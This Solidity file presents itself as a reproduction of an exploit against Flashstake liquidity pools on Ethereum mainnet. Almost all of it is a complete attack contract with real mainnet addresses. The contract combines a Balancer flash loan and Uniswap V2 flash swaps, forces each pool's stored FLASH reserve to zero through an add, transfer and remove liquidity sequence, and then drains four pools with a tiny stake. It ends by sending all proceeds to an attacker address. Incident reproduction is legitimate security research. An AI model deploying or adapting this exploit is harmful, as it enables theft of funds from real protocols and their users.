// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-21 Flashstake incident (Ethereum mainnet).
// Same calls as the Foundry suite, with no cheats: a no-fee Balancer flash loan supplies the WETH
// and DAI working capital, and the AMP and XIO legs are Uniswap V2 flash swaps repaid in kind, so
// the contract starts empty and every token left after the loans are repaid is pure profit.
//
// Each Flashstake Pool prices with two stored numbers, reserveFlashAmount and reserveAltAmount, but
// pays a liquidity withdrawal from its real token balance (which includes FLASH sent straight in)
// and then subtracts the whole payment from reserveFlashAmount. Add a sliver of liquidity, push
// FLASH directly into the pool sized so the burn pays exactly reserveFlashAmount, remove the
// liquidity, and the stored FLASH reserve is driven to 0 while reserveAltAmount is untouched. The
// stake payout getAPYStake(in) = in*fee*reserveAltAmount / (reserveFlashAmount*1000 + in*fee) with
// reserveFlashAmount == 0 is the entire reserveAltAmount for any input, so a 1e-6 FLASH stake drains
// each pool of every paired token it holds. Four pools, one transaction.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IFlashstakePool is IERC20 {
    function reserveFlashAmount() external view returns (uint256);
    function reserveAltAmount() external view returns (uint256);
    function getLPFee() external view returns (uint256);
}

interface IFlashApp {
    function pools(address token) external view returns (address);
    function swap(uint256 altQuantity, address token, uint256 expectedOutput) external returns (uint256);
    function addLiquidityInPool(
        uint256 amountFLASH,
        uint256 amountALT,
        uint256 amountFLASHMin,
        uint256 amountALTMin,
        address token
    ) external;
    function removeLiquidityInPool(uint256 liquidity, address token) external;
}

interface IFlashProtocol {
    function stake(
        uint256 amountIn,
        uint256 expiry,
        address receiver,
        bytes calldata data
    ) external returns (uint256, uint256, bytes32);
}

interface IBalancerVault {
    function flashLoan(
        address recipient,
        address[] calldata tokens,
        uint256[] calldata amounts,
        bytes calldata userData
    ) external;
}

interface IUniswapV2Pair {
    function token0() external view returns (address);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    address constant FLASH = 0x20398aD62bb2D930646d45a6D4292baa0b860C1f;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant DAI = 0x6B175474E89094C44Da98b954EedeAC495271d0F;
    address constant AMP = 0xfF20817765cB7f73d4bde2e66e067E58D11095C2;
    address constant XIO = 0x0f7F961648aE6Db43C75663aC7E5414Eb79b5704;

    IFlashApp constant APP = IFlashApp(0xb0aeae6E204Bd95911EaD25263d7078954fb7fB0);
    IFlashProtocol constant PROTOCOL = IFlashProtocol(0x15EB0c763581329C921C8398556EcFf85Cc48275);
    IBalancerVault constant BALANCER = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
    IUniswapV2Pair constant AMP_WETH = IUniswapV2Pair(0x08650bb9dc722C9c8C62E79C2BAfA2d3fc5B3293);
    IUniswapV2Pair constant XIO_WETH = IUniswapV2Pair(0xE0cc5aFc0FF2c76183416Fb8d1a29f6799FB2cdF);

    uint256 stakeAmount = 1e12; // 1e-6 FLASH; one wei more per stake so the stake ids differ

    function run() external payable {
        uint256 swapIn = wethSwapAmount();
        address[] memory tokens = new address[](2);
        uint256[] memory amounts = new uint256[](2);
        tokens[0] = DAI;
        tokens[1] = WETH;
        // What the pools take, plus the 2% margin the attack tx borrowed.
        amounts[0] = (IFlashstakePool(APP.pools(DAI)).reserveAltAmount() / 2 + 1) * 102 / 100;
        amounts[1] = (2 * swapIn + IFlashstakePool(APP.pools(WETH)).reserveAltAmount()) * 102 / 100;
        BALANCER.flashLoan(address(this), tokens, amounts, "");

        // The flash loans are repaid; every token left over is profit. Hand it to the attacker EOA.
        IERC20(WETH).transfer(ATTACKER, IERC20(WETH).balanceOf(address(this)));
        IERC20(DAI).transfer(ATTACKER, IERC20(DAI).balanceOf(address(this)));
        IERC20(AMP).transfer(ATTACKER, IERC20(AMP).balanceOf(address(this)));
        IERC20(XIO).transfer(ATTACKER, IERC20(XIO).balanceOf(address(this)));
        IERC20(FLASH).transfer(ATTACKER, IERC20(FLASH).balanceOf(address(this)));
    }

    function receiveFlashLoan(
        address[] calldata,
        uint256[] calldata amounts,
        uint256[] calldata,
        bytes calldata
    ) external {
        require(msg.sender == address(BALANCER), "not vault");

        // WETH pool: buy most of its FLASH, then drain it. The WETH paid here comes back with the stake.
        uint256 swapIn = wethSwapAmount();
        IERC20(WETH).approve(address(APP), swapIn);
        APP.swap(swapIn, WETH, 0);
        drain(WETH, 1);

        // DAI pool.
        drain(DAI, 2);

        // AMP pool, and nested inside its callback the XIO pool, each paired token flash-swapped from Uniswap V2.
        flashSwap(AMP_WETH, AMP, IFlashstakePool(APP.pools(AMP)).reserveAltAmount() / 7 + 1);

        IERC20(DAI).transfer(address(BALANCER), amounts[0]);
        IERC20(WETH).transfer(address(BALANCER), amounts[1]);
    }

    function flashSwap(IUniswapV2Pair pair, address token, uint256 amount) internal {
        if (pair.token0() == token) pair.swap(amount, 0, address(this), hex"00");
        else pair.swap(0, amount, address(this), hex"00");
    }

    function uniswapV2Call(address, uint256 amount0, uint256 amount1, bytes calldata) external {
        uint256 borrowed = amount0 + amount1;
        uint256 repay = borrowed * 1000 / 997 + 1;
        if (msg.sender == address(AMP_WETH)) {
            drain(AMP, 7);
            IERC20(AMP).transfer(msg.sender, repay);
            flashSwap(XIO_WETH, XIO, IFlashstakePool(APP.pools(XIO)).reserveAltAmount() / 2 + 1);
        } else {
            require(msg.sender == address(XIO_WETH), "not pair");
            drain(XIO, 2);
            IERC20(XIO).transfer(msg.sender, repay);
        }
    }

    // Add 1/divisor of the pool's reserves as liquidity, push FLASH into the pool, remove the liquidity, stake.
    function drain(address token, uint256 divisor) internal {
        IFlashstakePool pool = IFlashstakePool(APP.pools(token));

        uint256 addFlash = pool.reserveFlashAmount() / divisor;
        uint256 addAlt = divisor == 1 ? pool.reserveAltAmount() : pool.reserveAltAmount() / divisor + 1;
        IERC20(FLASH).approve(address(APP), addFlash);
        IERC20(token).approve(address(APP), addAlt);
        APP.addLiquidityInPool(addFlash, addAlt, 0, 0, token);

        // The transfer that makes burn() pay exactly reserveFlashAmount: lp * (balance + d) / totalSupply == reserve.
        uint256 lp = pool.balanceOf(address(this));
        uint256 target = (pool.reserveFlashAmount() * pool.totalSupply() + lp - 1) / lp;
        IERC20(FLASH).transfer(address(pool), target - IERC20(FLASH).balanceOf(address(pool)));
        pool.approve(address(APP), lp);
        APP.removeLiquidityInPool(lp, token);

        // reserveFlashAmount is now 0, so any stake is paid the pool's whole reserveAltAmount.
        IERC20(FLASH).approve(address(PROTOCOL), stakeAmount);
        PROTOCOL.stake(stakeAmount, 1, address(APP), abi.encode(token, uint256(0)));
        stakeAmount++;
    }

    // The WETH that buys 30/31 of the WETH pool's FLASH: out = in*fee*rF / (rA*1000 + in*fee) = rF*30/31.
    function wethSwapAmount() internal view returns (uint256) {
        IFlashstakePool pool = IFlashstakePool(APP.pools(WETH));
        return pool.reserveAltAmount() * 30_000 / pool.getLPFee();
    }
}
